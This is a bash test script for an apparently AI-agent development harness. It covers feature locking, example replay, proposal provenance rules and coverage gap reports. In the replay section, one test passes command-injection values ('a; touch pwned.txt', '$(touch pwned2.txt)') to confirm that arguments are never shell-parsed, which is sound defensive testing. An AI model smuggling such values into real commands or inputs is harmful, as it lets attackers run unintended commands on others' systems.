#!/bin/bash
# Self-contained tests for the harness scripts (no real claude needed).
set -uo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
PASS=0; FAIL=0
LOGD="$(mktemp -d)"   # per-run log dir (no fixed /tmp names)
ok()   { echo "  ✓ $1"; PASS=$((PASS+1)); }
bad()  { echo "  ✗ $1"; FAIL=$((FAIL+1)); }
out_has() { local pat="$1" o; shift; o="$("$@" 2>&1)"; grep -q -- "$pat" <<<"$o"; } # avoids SIGPIPE from grep -q under pipefail
check() { if eval "$2"; then ok "$1"; else bad "$1"; fi; }

new_project() { # n_features
  P="$(mktemp -d)"; cd "$P"
  git init -q; git config user.email t@t; git config user.name t
  "$ROOT/scripts/harness-setup.sh" >/dev/null
  jq -n --argjson n "$1" '{project:"t",features:[range(1;$n+1)|{id:("F"+(.|tostring|("00"+.)[-3:])),category:"functional",priority:.,description:("feature "+(.|tostring)),steps:["do it"],passes:false}]}' > .harness/feature_list.json
  printf '#!/bin/bash\nexit 0\n' > .harness/init.sh; chmod +x .harness/init.sh
  "$ROOT/scripts/harness-setup.sh" --finalize >/dev/null
  jq '.claude_bin="'"$ROOT"'/tests/fake-claude.sh"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null
  git add -A; git commit -qm cfg
}

echo "feature-list.sh"
new_project 3
FL=.harness/feature-list.sh
check "validate ok"              '$FL validate >/dev/null'
check "next is F001"             '[[ "$($FL next | cut -f1)" == F001 ]]'
check "claim hides from next"    '$FL claim F001 >/dev/null; [[ "$($FL next | cut -f1)" == F002 ]]'
check "claimed lists F001"       '[[ "$($FL claimed)" == F001 ]]'
check "pass counts"              '$FL pass F001 >/dev/null; [[ "$($FL stats)" == "1/3 passing (0 awaiting verification)" ]]'
check "fail records note"        '$FL fail F001 "boom" >/dev/null; [[ "$(jq -r .features[0].notes .harness/feature_list.json)" == boom ]]'
check "unknown id rejected"      '! $FL pass F999 >/dev/null 2>&1'
check "lock ok after status edits" '$FL verify-lock'
jq '.features[1].steps=["changed"]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "spec edit detected"       '! $FL verify-lock 2>/dev/null'
check "restore fixes spec"       '$FL restore >/dev/null && $FL verify-lock'
check "done false until all pass" '! $FL done'
for i in F001 F002 F003; do $FL pass $i >/dev/null; done
check "done true when all pass"  '$FL done'

echo "examples + RED"
new_project 2
jq '.features[0].verify=["test -f impl.txt"] | .features[0].examples=[{id:"EX001",name:"n",input:{a:1},expect:{status:400},assertions:{status:"exact"}}]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "valid examples accepted"      '$FL validate >/dev/null'
check "examples listed"              '[[ "$($FL examples F001 | cut -f1)" == F001 ]]'
check "examples-missing lists F002"  '[[ "$($FL examples-missing)" == F002 ]]'
check "claim refused before RED"     '! $FL claim F001 >/dev/null 2>&1'
touch impl.txt
check "red refused when already green" '! $FL red F001 >/dev/null 2>&1'
rm impl.txt
check "red recorded when verify fails" '$FL red F001 >/dev/null'
check "claim allowed after RED"      '$FL claim F001 >/dev/null'
check "claim needs no RED without examples" '$FL claim F002 >/dev/null'
$FL fail F001 "x" >/dev/null
check "RED required again after a failure" '! $FL claim F001 >/dev/null 2>&1'
check "red --skip satisfies the gate" '$FL red F001 --skip "already exists" >/dev/null && $FL claim F001 >/dev/null'
check "red --note needs verify-less feature" '! $FL red F002 >/dev/null 2>&1 && $FL red F002 --note "ran it, got 404" >/dev/null'
$FL lock >/dev/null
jq '.features[0].examples[0].expect={status:200}' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "editing an example breaks the lock" '! $FL verify-lock 2>/dev/null'
check "restore reverts the example"  '$FL restore >/dev/null && [[ "$(jq -r .features[0].examples[0].expect.status .harness/feature_list.json)" == 400 ]]'
jq '.features[0].examples[0].id="X1"' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "bad example id rejected"      '! $FL validate >/dev/null 2>&1'
jq '.features[0].examples[0].id="EX001" | .features[0].examples[0].expect={}' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "empty expect rejected"        '! $FL validate >/dev/null 2>&1'
jq '.features[0].examples[0].expect={status:400} | .features[0].examples[0].assertions={status:"fuzzy"}' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "unknown assertion mode rejected" '! $FL validate >/dev/null 2>&1'

echo "replay engine"
new_project 2
RP=.harness/replay.sh
set_replay() { jq --argjson r "$1" '.replay = $r' .harness/config.json > .harness/c && mv .harness/c .harness/config.json; }
set_ex() { jq --argjson e "$1" '.features[0].examples = $e' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; }
# cli adapter
set_replay '{"adapter":"cli","command":"echo","timeout_seconds":10}'
set_ex '[{"id":"EX001","name":"echo","input":{"args":["hello","world"]},"expect":{"exit_code":0,"stdout":"hello world"}},{"id":"EX002","name":"regex","input":{"args":["v1.2.3"]},"expect":{"stdout":"^v[0-9.]+$"},"assertions":{"stdout":"regex"}}]'
check "cli examples pass"              '$RP F001 >$LOGD/r1.log 2>&1; [[ $? -eq 0 ]] && grep -q "2/2 examples passed" $LOGD/r1.log'
check "evidence written"               '[[ "$(jq -r .status .harness/evidence/F001/EX001/result.json)" == pass && -f .harness/evidence/F001/EX001/actual.json ]]'
set_ex '[{"id":"EX001","name":"wrong","input":{"args":["hello"]},"expect":{"stdout":"bye"}}]'
check "mismatch fails with diff"       '$RP F001 >$LOGD/r2.log 2>&1; [[ $? -eq 1 ]] && grep -q "expected \"bye\" got \"hello\"" $LOGD/r2.log'
set_ex '[{"id":"EX001","name":"missing key","input":{"args":["x"]},"expect":{"nope":1}}]'
check "missing actual key fails"       '! $RP F001 >/dev/null 2>&1'
set_replay '{"adapter":"cli","command":"/no/such/binary"}'
set_ex '[{"id":"EX001","name":"n","input":{"args":[]},"expect":{"exit_code":0}}]'
check "unrunnable command is BLOCKED (3)" '$RP F001 >/dev/null 2>&1; [[ $? -eq 3 ]]'
set_replay '{"adapter":"cli","command":""}'
check "unconfigured replay exits 4"    '$RP F001 >/dev/null 2>&1; [[ $? -eq 4 ]]'
set_replay '{"adapter":"cli","command":"echo"}'
set_ex '[{"id":"EX001","name":"inj","input":{"args":["a; touch pwned.txt","$(touch pwned2.txt)"]},"expect":{"exit_code":0}}]'
check "args are never shell-parsed"    '$RP F001 >/dev/null 2>&1; [[ ! -e pwned.txt && ! -e pwned2.txt ]]'
check "--list prints examples"         '[[ "$($RP F001 --list)" == "EX001	inj" ]]'
# http adapter against a real server
mkdir -p $LOGD/www && echo -n "hi there" > $LOGD/www/hello.txt && echo '{"a":1,"b":[1,2]}' > $LOGD/www/data.json
PORT=$(python3 -c 'import socket;s=socket.socket();s.bind(("127.0.0.1",0));print(s.getsockname()[1])')
(cd $LOGD/www && exec python3 -m http.server $PORT --bind 127.0.0.1 >/dev/null 2>&1) & SRV=$!
for _ in 1 2 3 4 5 6 7 8 9 10; do curl -s -o /dev/null http://127.0.0.1:$PORT/ && break; sleep 0.3; done
set_replay '{"adapter":"http","base_url":"http://127.0.0.1:'$PORT'"}'
set_ex '[{"id":"EX001","name":"text","input":{"path":"/hello.txt"},"expect":{"status":200,"body":"hi there"}},{"id":"EX002","name":"json partial","input":{"path":"/data.json"},"expect":{"status":200,"body":{"a":1}}},{"id":"EX003","name":"404","input":{"path":"/nope"},"expect":{"status":404}},{"id":"EX004","name":"header","input":{"path":"/data.json"},"expect":{"headers":{"content-type":"json"}},"assertions":{"headers":"partial"}}]'
check "http examples pass (exact, partial, status)" '$RP F001 >$LOGD/r3.log 2>&1; grep -q "3/4 examples passed" $LOGD/r3.log'
check "partial header with wrong substring fails"   'grep -q "FAIL  F001/EX004" $LOGD/r3.log'
set_ex '[{"id":"EX001","name":"json exact vs subset","input":{"path":"/data.json"},"expect":{"body":{"a":1}},"assertions":{"body":"exact"}}]'
check "exact is stricter than partial" '! $RP F001 >/dev/null 2>&1'
set_ex '[{"id":"EX001","name":"q","input":{"path":"/hello.txt","query":{"x":"a b"}},"expect":{"status":200}}]'
check "query params are encoded"       '$RP F001 --quiet >/dev/null 2>&1'
# red proves RED against the running app
set_ex '[{"id":"EX001","name":"not built yet","input":{"path":"/feature"},"expect":{"status":200}}]'
check "red passes when an example fails" '$FL red F001 >/dev/null 2>&1'
set_ex '[{"id":"EX001","name":"already works","input":{"path":"/hello.txt"},"expect":{"status":200}}]'
check "red refused when examples already pass" '! $FL red F001 >/dev/null 2>&1'
kill $SRV 2>/dev/null; wait $SRV 2>/dev/null
set_ex '[{"id":"EX001","name":"n","input":{"path":"/hello.txt"},"expect":{"status":200}}]'
check "server down: BLOCKED, and red cannot be proven" '$RP F001 >/dev/null 2>&1; [[ $? -eq 3 ]] && ! $FL red F001 >/dev/null 2>&1'
check "evidence and replay wrapper are git-ignored" 'grep -qxF "evidence/" .harness/.gitignore && grep -qxF "replay.sh" .harness/.gitignore'

echo "replay steps, fixtures, keep"
new_project 2
RP=.harness/replay.sh
jq '.replay = {adapter:"cli", command:"bash -c"}' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
# the cli adapter runs "bash -c <script>": fixtures create/remove a file named after the namespace
set_ex3() { jq --argjson e "$1" '.features[0].examples = $e' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; }
set_ex3 '[{"id":"EX001","name":"flow","steps":[{"name":"create","input":{"args":["echo one > flow-{{namespace}}.txt"]},"expect":{"exit_code":0}},{"name":"read","input":{"args":["cat flow-{{namespace}}.txt"]},"expect":{"stdout":"one"}},{"name":"append","input":{"args":["echo two >> flow-{{namespace}}.txt; cat flow-{{namespace}}.txt | tr \"\\n\" +"]},"expect":{"stdout":"one+two+"}}],"setup":[{"input":{"args":["echo seed > seed-{{namespace}}.txt"]}}],"cleanup":[{"input":{"args":["rm -f flow-{{namespace}}.txt seed-{{namespace}}.txt"]}}]}]'
check "multi-step example validates"      '$FL validate >/dev/null'
check "--steps numbers the steps"         '[[ "$($RP F001 --steps | cut -f1 | tr "\n" " ")" == "1 2 3 " ]]'
check "full flow passes, fixtures cleaned" '$RP F001 >$LOGD/s1.log 2>&1; [[ $? -eq 0 ]] && ! ls flow-*.txt seed-*.txt >/dev/null 2>&1'
check "evidence per step"                 '[[ -f .harness/evidence/F001/EX001/step-2/actual.json && -f .harness/evidence/F001/EX001/setup-1/actual.json ]]'
check "result lists 3 steps, not partial" '[[ "$(jq -r ".steps | length" .harness/evidence/F001/EX001/result.json)" == 3 && "$(jq -r .partial .harness/evidence/F001/EX001/result.json)" == false ]]'
$RP F001 --step 2 >$LOGD/s2.log 2>&1; rc2=$?
check "a lone later step fails (its precondition is missing)" '[[ $rc2 -eq 1 ]] && grep -q "steps 2-2 of 3" $LOGD/s2.log'
check "partial run is marked partial"     '[[ "$(jq -r .partial .harness/evidence/F001/EX001/result.json)" == true ]]'
check "partial evidence is not accepted"  '! .harness/report.sh check F001 >/dev/null 2>&1'
$RP F001 --from 1 --to 2 --keep >$LOGD/s3.log 2>&1
check "--from/--to + --keep leave data, say so" 'ls flow-*.txt >/dev/null 2>&1 && grep -q "kept test data: namespace ralph_F001_EX001_" $LOGD/s3.log'
rm -f flow-*.txt seed-*.txt
set_ex3 '[{"id":"EX001","name":"fails midway","steps":[{"input":{"args":["exit 3"]},"expect":{"exit_code":0}},{"input":{"args":["touch never.txt"]},"expect":{"exit_code":0}}],"cleanup":[{"input":{"args":["touch cleaned-{{namespace}}.txt"]}}]}]'
check "stops at the first failing step"   '$RP F001 >$LOGD/s4.log 2>&1; [[ $? -eq 1 && ! -e never.txt ]] && grep -q "step 1 exit_code" $LOGD/s4.log'
check "cleanup still runs after a failure" 'ls cleaned-*.txt >/dev/null 2>&1'
rm -f cleaned-*.txt
set_ex3 '[{"id":"EX001","name":"bad setup","setup":[{"input":{"args":["exit 9"]},"expect":{"exit_code":0}}],"input":{"args":["touch ran.txt"]},"expect":{"exit_code":0}}]'
check "failed setup aborts the example"   '$RP F001 >/dev/null 2>&1; [[ $? -ne 0 && ! -e ran.txt ]]'
check "out-of-range step is an error"     '! $RP F001 --step 9 >/dev/null 2>&1'
set_ex3 '[{"id":"EX001","name":"bad","steps":[{"input":{}}]}]'
check "step without expect rejected"      '! $FL validate >/dev/null 2>&1'
echo "proposals with add_examples"
new_project 2
jq '.features[0].examples=[{id:"EX001",name:"a",input:{},expect:{status:200}}]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null; git add -A; git commit -qm ex
check "next-example-id"                   '[[ "$($FL next-example-id F001)" == EX002 ]]'
echo '{"amend":[{"id":"F001","add_examples":[{"id":"EX002","name":"b","input":{},"expect":{"status":404}}]}]}' > $LOGD/p.json
check "propose add_examples"              '.harness/backlog.sh propose --by user --reason "ex" --file $LOGD/p.json >/dev/null 2>&1'
check "approving appends and re-locks"    '.harness/backlog.sh approve all >/dev/null 2>&1 && [[ "$($FL examples F001 | wc -l | tr -d " ")" == 2 ]] && $FL verify-lock'
echo '{"amend":[{"id":"F001","add_examples":[{"id":"EX002","name":"dup","input":{},"expect":{"status":1}}]}]}' > $LOGD/p2.json
check "duplicate example id is refused at propose time"   '! .harness/backlog.sh propose --by user --reason "dup" --file $LOGD/p2.json >/dev/null 2>&1'

echo "example provenance (confirmed_by)"
new_project 1
jq -n '{add:[{description:"n",steps:["x"],examples:[{id:"EX001",name:"a",confirmed_by:"user",input:{confirmed_by:"user"},expect:{status:1}}]}],
        amend:[{id:"F001",add_examples:[{id:"EX001",name:"b",confirmed_by:"user",input:{},expect:{status:2}}]}]}' > $LOGD/cb.json
cb() { jq -r --arg p "$1" '.proposals[] | select(.id == $p) | [.payload.add[0].examples[0].confirmed_by, .payload.amend[0].add_examples[0].confirmed_by, .payload.add[0].examples[0].input.confirmed_by] | join(",")' .harness/proposals.json; }
.harness/backlog.sh propose --by planner --reason "p" --file $LOGD/cb.json >/dev/null 2>&1
check "confirmed_by user is demoted without --confirmed"  '[[ "$(cb P001)" == "planner,planner,user" ]]'
.harness/backlog.sh propose --by planner --confirmed --reason "p" --file $LOGD/cb.json >/dev/null 2>&1
check "--confirmed keeps it for the planner"              '[[ "$(cb P002)" == "user,user,user" ]]'
.harness/backlog.sh propose --by coder --confirmed --reason "p" --file $LOGD/cb.json >/dev/null 2>&1
check "a coder proposal can never claim confirmation"     '[[ "$(cb P003)" == "planner,planner,user" ]]'
.harness/backlog.sh propose --by intake:github --confirmed --reason "p" --file $LOGD/cb.json >/dev/null 2>&1
check "an intake proposal can never claim confirmation"   '[[ "$(cb P004)" == "planner,planner,user" ]]'
check "approved spec keeps confirmed_by"                  '.harness/backlog.sh approve P002 >/dev/null 2>&1 && out_has "\"confirmed_by\":\"user\"" $FL examples F001 && $FL verify-lock'
jq '.add[0].examples[0].confirmed_by="agent" | del(.amend)' $LOGD/cb.json > $LOGD/cb2.json
check "unknown confirmed_by value is refused"             '! .harness/backlog.sh propose --by planner --reason "bad" --file $LOGD/cb2.json >/dev/null 2>&1'

echo "feature assumptions"
new_project 2
FL=.harness/feature-list.sh
set_as() { jq --argjson a "$1" '.features[0].assumptions = $a' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; }
check "a feature without assumptions is valid"   '$FL validate >/dev/null'
set_as '["blank text counts as empty"]'
check "string assumptions are valid"             '$FL validate >/dev/null'
set_as '[]'
check "an empty list is valid"                   '$FL validate >/dev/null'
for bad_as in '"one"' '[""]' '["  "]' '[1]' '[{"a":1}]' 'false' 'null'; do
  set_as "$bad_as"
  check "assumptions $bad_as is refused"         '! $FL validate >/dev/null 2>&1'
done
check "the refusal names assumptions"            'out_has "assumptions" $FL validate'
set_as '["a"]'; $FL lock >/dev/null; set_as '["b"]'
check "editing an assumption breaks the lock"    '! $FL verify-lock 2>/dev/null'
check "restore reverts it"                       '$FL restore >/dev/null && [[ "$(jq -r ".features[0].assumptions[0]" .harness/feature_list.json)" == a ]]'

new_project 2
BL=.harness/backlog.sh
F=.harness/feature_list.json
as() { jq -c --arg id "$1" '.features[] | select(.id == $id) | .assumptions' $F; }
prop() { echo "$1" > $LOGD/as.json; $BL propose --by "${2:-planner}" --reason "as" --file $LOGD/as.json >/dev/null 2>&1 && $BL approve all >/dev/null 2>&1; }
check "add carries assumptions"                  'prop "{\"add\":[{\"description\":\"n\",\"steps\":[\"s\"],\"assumptions\":[\"a\"]}]}" && [[ "$(as F003)" == "[\"a\"]" ]]'
check "a blank assumption is refused at propose" '! prop "{\"add\":[{\"description\":\"m\",\"steps\":[\"s\"],\"assumptions\":[\"\"]}]}"'
$FL claim F003 >/dev/null; $FL pass F003 >/dev/null; git add -A; git commit -qm passed
echo '{"amend":[{"id":"F003","assumptions":["b"]}]}' > $LOGD/as.json
check "a pending proposal changes nothing"       '$BL propose --by coder --reason "as" --file $LOGD/as.json >/dev/null 2>&1 && [[ "$(as F003)" == "[\"a\"]" ]] && $FL verify-lock'
check "approval replaces the list and re-locks"  '$BL approve all >/dev/null 2>&1 && [[ "$(as F003)" == "[\"b\"]" ]] && $FL verify-lock'
check "a passing feature returns to todo"        '[[ "$(jq -r ".features[2].status" $F)" == todo ]]'
check "amending another field keeps them"        'prop "{\"amend\":[{\"id\":\"F003\",\"priority\":9}]}" && [[ "$(as F003)" == "[\"b\"]" ]]'
check "an empty list clears them"                'prop "{\"amend\":[{\"id\":\"F003\",\"assumptions\":[]}]}" && [[ "$(as F003)" == "[]" ]]'
$FL ask F001 "which?" >/dev/null
check "a needs_human feature keeps its question" 'prop "{\"amend\":[{\"id\":\"F001\",\"assumptions\":[\"c\"]}]}" && [[ "$(jq -r ".features[0] | .status + \"|\" + .question" $F)" == "needs_human|which?" ]] && [[ "$(as F001)" == "[\"c\"]" ]]'

has_all() { local f="$ROOT/$1" p; shift; for p in "$@"; do grep -qi -- "$p" "$f" || return 1; done; }
check "planner sweeps the seven points"          'has_all agents/planner.md "invalid or over-limit input" "existing data" "destructive" "output format" "default" "repeated or interrupted" "out of scope"'
check "planner outputs capped assumptions"       'has_all agents/planner.md "\"assumptions\"" "at most 8"'
check "/add shows assumptions per feature"       'has_all commands/add.md "each feature.s .assumptions."'
check "/backlog and intake show them"            'has_all commands/backlog.md "each feature.s .assumptions." && has_all commands/intake.md "each feature.s .assumptions."'
check "coder honours them and proposes a change" 'grep -q "Locked assumptions.*ask.*backlog.sh propose" "$ROOT/agents/coder.md"'
check "tester fails behaviour against them"      'grep -q "contradicts a locked assumption.*fail" "$ROOT/agents/tester.md"'
check "/backlog answer points to the amend"      'grep -q "contradicts a locked assumption" "$ROOT/commands/backlog.md"'

# a coder finds an assumption wrong: the amend is approved while the question is still open, then answered
new_project 1
$FL lock >/dev/null
echo '{"amend":[{"id":"F001","assumptions":["empty text errors"]}]}' > $LOGD/as.json
$BL propose --by coder --reason "as" --file $LOGD/as.json >/dev/null 2>&1; $FL ask F001 "P001: should empty text error?" >/dev/null
check "approve then answer hands the coder the new list" '$BL approve P001 >/dev/null 2>&1 && $FL answer F001 "yes, error" >/dev/null && [[ "$(jq -r ".features[0] | .status + \"|\" + .assumptions[0]" $F)" == "todo|empty text errors" ]]'
check "/backlog approves before it records the answer"   'grep -q "approve it first.*then record the answer" "$ROOT/commands/backlog.md"'
check "/backlog holds the answer when approval is refused" 'grep -q "do not record the answer yet" "$ROOT/commands/backlog.md"'
check "/backlog offers to reject an unwanted amend"      'grep -q "confirms the assumption.*backlog.sh reject" "$ROOT/commands/backlog.md"'
check "coder names the proposal in its question"         'grep -q "proposal id in the question" "$ROOT/agents/coder.md"'
check "coder does not build against a still-locked assumption" 'grep -q "answer contradicts a still-locked assumption.*do not build" "$ROOT/agents/coder.md"'

# a real run asked "Approve?" after showing nothing: the question itself must carry what gets locked
ask="$(grep -A8 '^4\. Approval' "$ROOT/commands/add.md")"
check "the approval question carries examples, assumptions, verify" 'grep -q "question text itself.*input.*expect.*assumption.*verify" <<<"$ask"'
check "the approval question shows all of them"    'grep -q "all of them, never a selection" <<<"$ask"'
check "it may not point at text elsewhere"         'grep -q "never refer to a summary" <<<"$ask"'
check "--approve still prints the full proposal"   'grep -q -- "--approve.*final answer" <<<"$ask"'

echo "coverage engine + gaps"
new_project 2
CV=.harness/coverage.sh
printf 'def f(x):\n    if x:\n        return 1\n    return 2\n\ndef g(y):\n    if y > 1:\n        return "a"\n    return "b"\n' > app.py
git add -A; git commit -qm base
printf '\ndef h(z):\n    if z:\n        return 1\n    return 0\n' >> app.py; git add -A; git commit -qm "feat: F001"
cat > $LOGD/fakecov.json <<'EOF2'
{"meta":{"version":"7.0","branch_coverage":true},"files":{"app.py":{"missing_lines":[4,9,12,13],"missing_branches":[[2,4],[7,9],[11,12]],"summary":{"covered_lines":10,"num_statements":14,"num_branches":6,"covered_branches":3}}},"totals":{}}
EOF2
jq --arg c "cp $LOGD/fakecov.json \$COVERAGE_JSON" '.coverage.cmd = $c' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "run writes normalized repository report" '$CV run --id F001 --since HEAD~1 >$LOGD/c1.log 2>&1; jq -e ".schema_version == 1 and .scope == \"repository\" and .summary.lines.covered == 10 and .summary.branches.total == 6" .harness/coverage/repository.json >/dev/null'
check "percentages are rounded but covered/total kept" '[[ "$(jq -r .summary.branches.percent .harness/coverage/repository.json)" == 50 && "$(jq -r .files[0].branches.covered .harness/coverage/repository.json)" == 3 ]]'
check "changed-file report is labelled, not 'feature coverage'" 'jq -e ".scope == \"changed_files\" and (.note | test(\"not feature coverage\")) and (.files | length) == 1 and .files[0].diff_ranges == [[10,14]]" .harness/coverage/F001.json >/dev/null'
check "gaps only for the changed lines" '$CV gaps F001 >$LOGD/c2.log 2>&1; [[ "$(jq -r "[.gaps[] | .line] | join(\",\")" .harness/coverage/F001-gaps.json)" == "11,13" ]]'
check "gaps outside the diff are excluded"   '! jq -e ".gaps[] | select(.line == 2 or .line == 7)" .harness/coverage/F001-gaps.json >/dev/null'
check "--all includes the whole changed file" '$CV gaps F001 --all >/dev/null 2>&1; jq -e ".gaps[] | select(.line == 2)" .harness/coverage/F001-gaps.json >/dev/null'
$CV gaps F001 >/dev/null 2>&1
check "gap has source context + in_diff"     'jq -e ".gaps[0] | .in_diff == true and (.snippet | length) > 0 and .classification == null" .harness/coverage/F001-gaps.json >/dev/null'
check "md lists UNCLASSIFIED gaps"           'grep -q "UNCLASSIFIED" .harness/coverage/F001-gaps.md && grep -q "never taken" .harness/coverage/F001-gaps.md'
check "check fails while unclassified"       '! $CV check F001 >/dev/null 2>&1'
G1="$(jq -r '.gaps[0].id' .harness/coverage/F001-gaps.json)"
check "verified_by_probe needs evidence"     '! $CV classify F001 $G1 verified_by_probe high "ran it" >/dev/null 2>&1'
check "bad class / confidence rejected"      '! $CV classify F001 $G1 bogus high "x" >/dev/null 2>&1 && ! $CV classify F001 $G1 needs_example maybe "x" >/dev/null 2>&1'
check "classify records it"                  '$CV classify F001 $G1 needs_example high "empty z is not in the contract" "" "propose an example" >/dev/null 2>&1 && [[ "$(jq -r ".gaps[0].classification" .harness/coverage/F001-gaps.json)" == needs_example ]]'
check "md shows the classification"          'grep -q "Classification: needs_example (confidence high)" .harness/coverage/F001-gaps.md'
$CV gaps F001 >/dev/null 2>&1
check "classification survives regeneration" '[[ "$(jq -r ".gaps[] | select(.id == \"$G1\") | .classification" .harness/coverage/F001-gaps.json)" == needs_example ]]'
for g in $(jq -r '.gaps[] | select(.classification == null) | .id' .harness/coverage/F001-gaps.json); do $CV classify F001 $g inconclusive low "unknown" >/dev/null; done
check "check passes once all are classified" '$CV check F001 >/dev/null 2>&1'
check "show summarizes"                      'out_has "unclassified: 0" $CV show F001'
# no branch data => null, never 0%
jq '.meta.branch_coverage = false' $LOGD/fakecov.json > $LOGD/fakecov2.json
jq --arg c "cp $LOGD/fakecov2.json \$COVERAGE_JSON" '.coverage.cmd = $c' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "no branch data => branches null (not 0%)" '$CV run --id F001 --since HEAD~1 >/dev/null 2>&1; jq -e ".summary.branches == null and .files[0].branches == null and .files[0].missing_branches == null" .harness/coverage/F001.json >/dev/null && out_has "branches n/a" $CV show F001'
jq '.coverage.cmd = "true"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "cmd that writes no JSON exits 4"      '$CV run >/dev/null 2>&1; [[ $? -eq 4 ]]'
jq '.coverage.cmd = "" | .coverage.tool = "cobol"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "unsupported tool exits 4"             '$CV run >/dev/null 2>&1; [[ $? -eq 4 ]]'
check "coverage reports are git-ignored, baseline is not" 'grep -qxF "coverage/*" .harness/.gitignore && grep -qxF "!coverage/baseline.json" .harness/.gitignore && grep -qxF "coverage.sh" .harness/.gitignore'
# report.sh embeds the coverage honestly labelled
new_project 2
jq '.replay = {adapter:"cli", command:"echo"}' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
mkdir -p .harness/coverage
echo '{"scope":"changed_files","note":"changed-file coverage, not feature coverage","since":"x","tool":"coverage.py","tool_version":"7","commit_sha":"abc","tests_exit_code":0,"summary":{"lines":{"covered":1,"total":2},"branches":null,"files":1},"repository_summary":{}}' > .harness/coverage/F001.json
echo '{"gaps":[{"id":"G1","classification":null},{"id":"G2","classification":"needs_example"}]}' > .harness/coverage/F001-gaps.json
$FL claim F001 >/dev/null; .harness/report.sh F001 pass "" >/dev/null 2>&1
check "report.json carries labelled coverage + gap counts" 'jq -e ".coverage.scope == \"changed_files\" and .coverage.gaps.total == 2 and .coverage.gaps.unclassified == 1 and .coverage.gaps.by_class.needs_example == 1" .harness/evidence/F001/report.json >/dev/null && grep -q "not feature coverage" .harness/evidence/F001/report.md'
# real coverage.py, when available
PYC=""; for c in python3 "$ROOT/../.venv/bin/python"; do "$c" -m coverage --version >/dev/null 2>&1 && "$c" -m pytest --version >/dev/null 2>&1 && PYC="$c" && break; done
if [[ -n "$PYC" ]]; then
  new_project 2
  mkdir tests; printf 'def checkout(cart):\n    if cart:\n        return 200\n    return 400\n' > cart.py
  printf 'from cart import checkout\ndef test_ok():\n    assert checkout([1]) == 200\n' > tests/test_cart.py
  git add -A; git commit -qm base
  printf '\ndef extra(a):\n    if a:\n        return 1\n    return 2\n' >> cart.py; git add -A; git commit -qm "feat: F001"
  check "real coverage.py: branch gap found in the diff only" '$CV run --id F001 --since HEAD~1 >$LOGD/c9.log 2>&1 && $CV gaps F001 >/dev/null 2>&1 && jq -e "(.gaps | length) >= 1 and all(.gaps[]; .line >= 6)" .harness/coverage/F001-gaps.json >/dev/null'
fi

echo "coverage: node (istanbul) + go"
new_project 2
CV=.harness/coverage.sh
mkdir -p node_modules/x test; printf 'l1\nl2\nl3\nl4\nl5\nl6\n' > app.js; echo 1 > node_modules/x/i.js; echo 1 > test/app.test.js; git add -A -f; git commit -qm base
printf 'l7\n' >> app.js; git add -A; git commit -qm "feat: F001"
jq -n --arg cwd "$PWD" '{
  ($cwd + "/app.js"): {path: ($cwd + "/app.js"), statementMap: {"0": {start: {line: 2}}, "1": {start: {line: 3}}, "2": {start: {line: 5}}}, s: {"0": 1, "1": 1, "2": 0},
     branchMap: {"0": {type: "if", loc: {start: {line: 2}}, locations: [{start: {line: 3}}, {start: {}}]}}, b: {"0": [1, 0]}},
  ($cwd + "/node_modules/x/i.js"): {path: ($cwd + "/node_modules/x/i.js"), statementMap: {"0": {start: {line: 1}}}, s: {"0": 0}, branchMap: {}, b: {}},
  ($cwd + "/test/app.test.js"): {path: ($cwd + "/test/app.test.js"), statementMap: {"0": {start: {line: 1}}}, s: {"0": 0}, branchMap: {}, b: {}}}' > $LOGD/istanbul.json
jq --arg c "cp $LOGD/istanbul.json \$COVERAGE_JSON" '.coverage.cmd = $c | .coverage.format = "istanbul" | .coverage.runner = "vitest"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "istanbul: converted, paths relative, node_modules/tests omitted" '$CV run --id F001 --since HEAD~1 >$LOGD/n1.log 2>&1; jq -e "(.files | map(.path)) == [\"app.js\"] and .tool == \"vitest\" and .branch_data == true" .harness/coverage/repository.json >/dev/null'
check "istanbul: lines by statement line, branches per path" 'jq -e ".files[0] | .lines.covered == 2 and .lines.total == 3 and .branches.covered == 1 and .branches.total == 2 and .missing_lines == [5]" .harness/coverage/repository.json >/dev/null'
check "istanbul: missing branch names the path" 'jq -e ".files[0].missing_branches[0] | .from_line == 2 and .to_line == null and .path_index == 2 and (.description | test(\"if path 2 of 2\"))" .harness/coverage/repository.json >/dev/null'
check "istanbul: gaps include the branch with its path index" '$CV gaps F001 --all >/dev/null 2>&1; jq -e "[.gaps[] | select(.kind == \"branch\" and .path_index == 2)] | length == 1" .harness/coverage/F001-gaps.json >/dev/null'
# detection + messages for the real runners
new_project 2
echo '{"name":"x","devDependencies":{"c8":"1"},"scripts":{"test":"true"}}' > package.json
check "node: runner in package.json but not installed => 4 with a hint" '.harness/coverage.sh run >$LOGD/n2.log 2>&1; [[ $? -eq 4 ]] && grep -q "npm install" $LOGD/n2.log'
echo '{"name":"x"}' > package.json
check "node: no runner at all => 4 with a hint" '.harness/coverage.sh run >$LOGD/n3.log 2>&1; [[ $? -eq 4 ]] && grep -q "no node coverage runner" $LOGD/n3.log'
# go cover profile
new_project 2
printf 'module example.com/x\n\ngo 1.21\n' > go.mod
printf 'package x\n\nfunc Checkout(n int) int {\n\tif n > 0 {\n\t\treturn 200\n\t}\n\treturn 400\n}\n' > cart.go
git add -A; git commit -qm base; printf '\n// more\n' >> cart.go; git add -A; git commit -qm "feat: F001"
